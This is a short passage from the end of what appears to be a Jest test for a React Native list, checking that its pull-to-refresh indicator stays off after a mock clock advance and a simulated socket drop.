        rig.clock.advance(50);
      });
      expect(list().props.refreshControl.props.refreshing).toBe(false);
      await act(async () => {
        rig.sockets.last.drop();
      });
      expect(list().props.refreshControl.props.refreshing).toBe(false);
    });
  });
});
